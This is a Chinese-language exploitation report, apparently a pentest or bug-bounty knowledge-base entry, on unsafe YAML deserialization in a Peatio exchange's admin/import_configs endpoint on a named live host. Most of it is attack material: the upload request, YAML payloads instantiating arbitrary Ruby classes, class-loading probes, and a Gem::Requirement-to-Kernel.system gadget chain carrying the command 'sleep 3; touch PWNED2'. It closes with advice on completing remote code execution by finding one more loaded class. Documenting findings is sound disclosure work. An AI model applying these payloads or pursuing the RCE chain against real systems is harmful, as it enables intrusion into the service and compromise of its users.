# Peatio admin/import_configs 不安全 YAML 反序列化（member JWT 可达，任意 Ruby 类实例化；RCE 本次未打通）

## 原理
服务端对上传文件执行 Ruby `YAML.load`（Ruby 2.6 / Psych 3.x 语义）：允许 YAML 别名、允许任意 `!ruby/object:` / `!ruby/hash:` 类实例化，即非 safe_load（Psych 4 默认行为）。**响应体就是反序列化结果**（经 JSON 序列化回显对象 ivar），可直接当判读 oracle。配合该端点缺失 admin ability 校验（见 kb: peatio-admin-airdrops-import-configs-missing-admin-authorize，finding #7064），任意注册用户（role=member）即可触发 → CWE-502 不安全反序列化。

## 前置条件
- 任意已注册并可登录的普通用户 JWT，aud=peatio（实测账号 artx69691793870668@mailinator.com，uid ID4D2D1FF059）。
- 请求直连目标（Python requests 设 trust_env=False），不经过平台代理；走代理可能行为不同。

## 入口请求
```
POST /api/v2/peatio/admin/import_configs HTTP/2
Host: api.fyn-ex.uk
Authorization: Bearer <member JWT>
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="p.yaml"
Content-Type: application/x-yaml

<YAML 载荷>
------x--
```

## 复现步骤与判据（逐步证明不安全加载语义）
step 1 — 非基础类被真实实例化（ActiveSupport::HashWithIndifferentAccess 构造成功并回显）：
```
---
zz: !ruby/hash:ActiveSupport::HashWithIndifferentAccess
  x: 1
```
→ HTTP 201，body `[["zz",{"x":1}]]`

step 2 — YAML 别名被允许（排除 Psych 4 的 YAML.load，其默认 aliases:false / safe_load）：
```
---
a: &x 1
b: *x
```
→ HTTP 201，body `[["a",1],["b",1]]`

step 3 — 任意 !ruby/object 类实例化（OpenStruct 被构造并回显 ivar）：
```
---
zz: !ruby/object:OpenStruct
  table:
    x: 1
```
→ HTTP 201，body `[["zz",{"table":{"x":1}}]]`

step 4 — 加载期异常外显为 500（未被业务 rescue 吞掉，可用作类加载探针的成败信号）：
```
}{
```
→ HTTP 500 `{"errors":["server.internal_error"]}`

**判定标准**：非基础类实例化成功且响应 201 回显对象内容 = 不安全 YAML.load 成立。

## 类加载探针（201=已加载可实例化；500=常量缺失未加载）
- 已确认目标加载：Gem::Requirement、Gem::RequestSet、Gem::Installer、Gem::SpecFetcher、Gem::Version、ERB、Net::BufferedIO、Net::WriteAdapter
- 已确认未加载：Gem::Package::TarReader、Gem::Package::TarReader::Entry（rubygems/package 未加载）

## RCE 进展（本次如实记录：未取得命令执行）
经典 Gem::Requirement 通用 gadget 链（Requirement → TarReader → Net::BufferedIO → Net::WriteAdapter → Gem::RequestSet → Kernel.system，`git_set` 命令执行）：
- 本地对照（Ruby 2.6.10 + Psych 3.1.0）：`git_set: "sleep 3; touch PWNED2"` → elapsed=3.05s、marker 落盘成功，链本身有效可 RCE。
- 远端同 payload：sleep 3 / sleep 6 均返回 500 且 elapsed≈0.53s、无延时 → 卡在 Gem::Package::TarReader 未加载。**只差一个目标已加载的 each 驱动类即可打通 RCE**（如发现目标额外加载了具备 each 迭代器语义的类，替换 TarReader 重试）。

## 失败时常见原因
- 500 server.internal_error：多半是 YAML 语法错误或类未加载。先用基础 YAML（`--- [b, a]` 应回 201 `["a","b"]`）排除语法问题；再用单类探针逐个判断类是否加载。
- 401/403：JWT 无效或 aud 不是 peatio（需经 barong 会话换发 aud=peatio 的 JWT）。
- 没有延时/无 marker ≠ 反序列化失败：入口本身已确认可用，只是 gadget 链在目标加载环境里断链；响应体回显可直接验证每一步。

## 原始证据（2026-11-05，api.fyn-ex.uk，同一 member JWT uid ID4D2D1FF059，requests trust_env=False 直连）
[1] 别名：file=`---\na: &x 1\nb: *x` → 201 body `[["a",1],["b",1]]`（别名被解析，排除 Psych4 safe_load）。
[2] file=`---\nzz: !ruby/hash:ActiveSupport::HashWithIndifferentAccess\n  x: 1` → 201 `[["zz",{"x":1}]]`（非白名单类被真实实例化）。
[3] file=`---\nzz: !ruby/object:OpenStruct\n  table:\n    x: 1` → 201 `[["zz",{"table":{"x":1}}]]`。
[4] 对照：file=`--- [b, a]` → 201 `["a","b"]`；file=`}{` 与 `!ruby/object:DoesNotExistXYZ` → 500 `{"errors":["server.internal_error"]}`（加载期异常未被 rescue 吞）。
[5] 类可用性：Gem::Requirement/Net::BufferedIO/Net::WriteAdapter/Gem::RequestSet/Gem::Installer/Gem::SpecFetcher/Gem::Version/ERB 均 201；Gem::Package::TarReader 与 TarReader::Entry 均 500（未加载）。
[6] 本地 Ruby 2.6.10 + Psych 3.1.0 用 Gem::Requirement+TarReader+Net::BufferedIO+WriteAdapter+RequestSet+Kernel.system 链 `git_set: "sleep 3; touch PWNED2"` elapsed=3.05s marker=true；同 payload 打远端 sleep3/sleep6 均 500 且 0.53s，无延时。

影响：不安全 YAML 反序列化（CWE-502），由未授权（member JWT 即可）的文件上传触发，任意类实例化在反序列化利用链具备时可直接 RCE；本次未取到命令执行，按实测如实标注。